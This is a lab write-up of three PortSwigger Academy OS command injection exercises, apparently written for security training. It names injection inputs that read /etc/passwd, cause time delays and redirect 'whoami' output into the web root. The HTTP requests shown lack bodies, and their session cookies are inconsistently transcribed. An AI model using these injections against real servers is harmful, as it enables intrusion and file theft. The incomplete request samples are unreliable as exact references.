# OS Command Injection - PortSwigger Web Security Academy

![Command Injection](images/overview/command-injection.png)

﷽

## Concept

OS command injection is a vulnerability that allows an attacker to execute arbitrary operating system commands on the server hosting the application. It typically occurs when user-supplied data is passed unsanitized to a system shell (e.g. via `system()`, `exec()`, `popen()`, or similar functions). Consequences include reading arbitrary files, exfiltrating data, pivoting to internal networks, and full server compromise.

Prevention involves avoiding shell execution of user input, using safe API alternatives, strict input validation, and running the application with least privileges.

---

<details>
<summary>1. OS command injection, simple case</summary>

**Screenshots:**

![Product page stock check](images/01-os-command-injection-simple-case/01-product-page-stock-check.png)
![Burp stock request response](images/01-os-command-injection-simple-case/02-burp-stock-request-response.png)
![Test pipe character syntax error](images/01-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)
![Command injection etc passwd](images/01-os-command-injection-simple-case/04-command-injection-etc-passwd.png)
![Completed](images/01-os-command-injection-simple-case/05-completed.png)
![Product page overview](images/01-os-command-injection-simple-case/06-product-page-overview.png)

The lab has an OS command injection vulnerability in the stock check feature (`/product/stock`). The application passes user input to a system shell.

Testing injection with a pipe character causes a syntax error, confirming command execution context:

```http
POST /product/stock HTTP/2
Host: 0a9d00c30458144e84057349009a0097.web-security-academy.net
Cookie: session=r9GayMust3eFisxrLIVgsdTedoqpmv99
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Injecting `& cat /etc/passwd` (or similar shell metacharacter) to read `/etc/passwd`:

```http
POST /product/stock HTTP/2
Host: 0a9d00c30458144e84057349009a0097.web-security-academy.net
Cookie: session=r9GayMust3eF1sxrl3VQ6dTBdSqpmve9
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The response returns the contents of `/etc/passwd`.

</details>

---

<details>
<summary>2. Blind OS command injection with time delays</summary>

**Screenshots:**

![Feedback page](images/02-blind-time-delays/01-feedback-page.png)
![Burp normal feedback submit](images/02-blind-time-delays/02-burp-normal-feedback-submit.png)
![Test injection sleep 10](images/02-blind-time-delays/03-test-injection-sleep-10.png)
![Test injection sleep 10 spaced](images/02-blind-time-delays/04-test-injection-sleep-10-spaced.png)
![Response 10 sec delay](images/02-blind-time-delays/05-response-10-sec-delay.png)
![Completed](images/02-blind-time-delays/06-completed.png)

The lab has a blind OS command injection vulnerability in the feedback submit form (`/feedback/submit`). No output is returned, so time delays are used to confirm injection.

Normal feedback submission:

```http
POST /feedback/submit HTTP/2
Host: 0af5003304a3680c876f2f1d00c700c1.web-security-academy.net
Cookie: session=pTskZadYmdfTbtWoSNNSzoTdegi lq7kZ
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Testing injection with `sleep 10`:

```http
POST /feedback/submit HTTP/2
Host: 0af5003304a3680c876f2f1d00c700c1.web-security-academy.net
Cookie: session=pTskZ3dYmdfTbtWoSNNSzOTdegi Iq7kZ
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The response takes approximately 10 seconds, confirming blind command execution via `sleep 10`.

</details>

---

<details>
<summary>3. Blind OS command injection with output redirection</summary>

**Screenshots:**

![Feedback page](images/03-blind-output-redirection/01-feedback-page.png)
![Burp normal feedback submit](images/03-blind-output-redirection/02-burp-normal-feedback-submit.png)
![Test injection sleep 10](images/03-blind-output-redirection/03-test-injection-sleep-10.png)
![Test injection sleep 10 v2](images/03-blind-output-redirection/04-test-injection-sleep-10-v2.png)
![Response 10 sec delay](images/03-blind-output-redirection/05-response-10-sec-delay.png)
![Injection whoami redirect](images/03-blind-output-redirection/06-injection-whoami-redirect.png)
![Get redirected output whoami](images/03-blind-output-redirection/07-get-redirected-output-whoami.png)
![Injection cat etc passwd redirect](images/03-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)
![Get redirected etc passwd](images/03-blind-output-redirection/09-get-redirected-etc-passwd.png)
![Completed](images/03-blind-output-redirection/10-completed.png)
![Burp whoami request](images/03-blind-output-redirection/11-burp-whoami-request.png)
![Burp cat etc passwd request](images/03-blind-output-redirection/12-burp-cat-etc-passwd-request.png)
![Completed confirmation](images/03-blind-output-redirection/13-completed-confirmation.png)

The lab has a blind OS command injection vulnerability with output redirection. Command output is not returned directly, so output is redirected to a file in the web root and then retrieved.

Confirming injection with `sleep 10`:

```http
POST /feedback/submit HTTP/2
Host: 0a170040043d41f2806d58be00ad0061.web-security-academy.net
Cookie: session=OxwNTqBésez4s5QzX16nkAphFaSESstD
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The response takes approximately 10 seconds.

Executing `whoami` and redirecting output to a file:

```http
POST /feedback/submit HTTP/2
Host: 0a170040043d41f2806d58be00ad0061.web-security-academy.net
Cookie: session=OxwNTqBésez4s5QzX16nkAphFaSESstD
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The output is written to a file (e.g. `/var/www/images/imoon07.txt`) and retrieved via:

```http
GET /image?filename=imoon07.txt HTTP/2
Host: 0a170040043d41f2806d58be00ad0061.web-security-academy.net
Cookie: session=OxwNTqBésez4s5QzX16nkAphFaSESstD
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Reading `/etc/passwd` via output redirection:

```http
POST /feedback/submit HTTP/2
Host: 0a170040043d41f2806d58be00ad0061.web-security-academy.net
Cookie: session=OxwNTqBésez4s5QzX16nkAphFaSESstD
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The contents of `/etc/passwd` are written to a file and retrieved via `/image?filename=21.jpg` (or similar).

</details>
